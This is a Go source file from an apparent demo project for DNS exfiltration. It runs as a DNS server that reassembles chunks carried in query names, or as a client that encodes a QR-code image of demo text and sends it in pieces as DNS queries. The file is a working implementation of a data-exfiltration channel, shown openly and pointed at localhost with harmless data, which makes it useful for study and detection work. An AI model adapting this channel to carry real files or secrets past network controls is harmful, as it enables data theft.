package main

import (
	"crypto/rand"
	"encoding/hex"
	"flag"
	"fmt"
	"log"
	"net"
	"os"
	"sync"
	"time"

	"github.com/tuananh/data-exfiltrate-via-dns/internal/exfil"
	"github.com/miekg/dns"
	"github.com/skip2/go-qrcode"
)

func main() {
	listen := flag.String("listen", ":15353", "DNS listen address (UDP and TCP); avoid :5353 if mDNS uses it")
	zone := flag.String("zone", "exfil.local", "Zone suffix for exfiltration labels (must match server)")
	resolver := flag.String("resolver", "127.0.0.1:15353", "Target DNS address for client mode (your exfil server)")
	text := flag.String("text", "DNS exfiltration demo — data rides in query names", "QR code payload text")
	runServer := flag.Bool("server", false, "Run DNS receiver")
	runClient := flag.Bool("client", false, "Generate QR PNG and exfiltrate via DNS queries")
	flag.Parse()

	if *runServer && *runClient {
		log.Fatal("choose either -server or -client")
	}
	if !*runServer && !*runClient {
		flag.Usage()
		os.Exit(2)
	}
	if *runServer {
		runDNSServer(*listen, *zone)
		return
	}
	runClientMode(*resolver, *zone, *text)
}

type sessionState struct {
	chunks   map[int][]byte
	lastSeen time.Time
}

type store struct {
	mu       sync.Mutex
	sessions map[string]*sessionState
	zone     string
}

func newStore(zone string) *store {
	s := &store{
		sessions: make(map[string]*sessionState),
		zone:     zone,
	}
	go s.evictLoop()
	return s
}

func (s *store) evictLoop() {
	t := time.NewTicker(2 * time.Minute)
	for range t.C {
		s.mu.Lock()
		now := time.Now()
		for id, st := range s.sessions {
			if now.Sub(st.lastSeen) > 5*time.Minute {
				delete(s.sessions, id)
			}
		}
		s.mu.Unlock()
	}
}

func (s *store) addChunk(sessionID string, seq int, payload []byte) (png []byte, done bool) {
	s.mu.Lock()
	defer s.mu.Unlock()
	st, ok := s.sessions[sessionID]
	if !ok {
		st = &sessionState{chunks: make(map[int][]byte)}
		s.sessions[sessionID] = st
	}
	st.chunks[seq] = append([]byte(nil), payload...)
	st.lastSeen = time.Now()

	if !exfil.SessionComplete(st.chunks) {
		return nil, false
	}
	png, err := exfil.AssembleFromChunks(st.chunks)
	if err != nil {
		log.Printf("assemble %s: %v", sessionID, err)
		return nil, false
	}
	delete(s.sessions, sessionID)
	return png, true
}

func runDNSServer(addr, zone string) {
	st := newStore(zone)
	h := func(w dns.ResponseWriter, r *dns.Msg) {
		m := new(dns.Msg)
		m.SetReply(r)
		m.Authoritative = true
		if len(r.Question) == 0 {
			_ = w.WriteMsg(m)
			return
		}
		q := r.Question[0]
		name := q.Name
		sessionID, seq, payload, ok := exfil.ParseQueryName(zone, name)
		if !ok {
			m.Rcode = dns.RcodeNameError
			_ = w.WriteMsg(m)
			return
		}
		log.Printf("chunk session=%s seq=%d bytes=%d", sessionID, seq, len(payload))

		if png, complete := st.addChunk(sessionID, seq, payload); complete {
			log.Printf("reconstructed PNG: %d bytes (session %s)", len(png), sessionID)
			exfil.TryRenderPNG(png)
		}

		m.Rcode = dns.RcodeSuccess
		m.Answer = append(m.Answer, &dns.A{
			Hdr: dns.RR_Header{Name: name, Rrtype: dns.TypeA, Class: dns.ClassINET, Ttl: 0},
			A:   net.IPv4(127, 0, 0, 1),
		})
		_ = w.WriteMsg(m)
	}

	dns.HandleFunc(".", h)
	go func() {
		s := &dns.Server{Addr: addr, Net: "udp", Handler: nil}
		log.Printf("DNS (UDP) listening on %s — zone suffix %q", addr, zone)
		if err := s.ListenAndServe(); err != nil {
			log.Fatal(err)
		}
	}()
	s := &dns.Server{Addr: addr, Net: "tcp", Handler: nil}
	log.Printf("DNS (TCP) listening on %s", addr)
	if err := s.ListenAndServe(); err != nil {
		log.Fatal(err)
	}
}

func runClientMode(serverAddr, zone, text string) {
	png, err := qrcode.Encode(text, qrcode.Medium, 256)
	if err != nil {
		log.Fatal(err)
	}
	log.Printf("QR PNG size: %d bytes", len(png))

	sessionID, err := randomSessionID()
	if err != nil {
		log.Fatal(err)
	}
	chunks := exfil.SplitPayload(png)
	log.Printf("session=%s chunks=%d", sessionID, len(chunks))

	c := new(dns.Client)
	c.Net = "udp"
	c.Timeout = 5 * time.Second

	for seq, raw := range chunks {
		name := exfil.BuildQueryName(zone, sessionID, seq, raw)
		if name == "" {
			log.Fatalf("chunk %d too large for protocol", seq)
		}
		m := new(dns.Msg)
		m.SetQuestion(dns.Fqdn(name), dns.TypeA)
		m.RecursionDesired = false
		_, _, err := c.Exchange(m, serverAddr)
		if err != nil {
			log.Fatalf("query %s: %v", name, err)
		}
		log.Printf("sent chunk %d/%d", seq+1, len(chunks))
	}
	fmt.Fprintf(os.Stderr, "Sent %d DNS queries to %s (session %s).\n", len(chunks), serverAddr, sessionID)
}

func randomSessionID() (string, error) {
	var b [4]byte
	if _, err := rand.Read(b[:]); err != nil {
		return "", err
	}
	return hex.EncodeToString(b[:]), nil
}
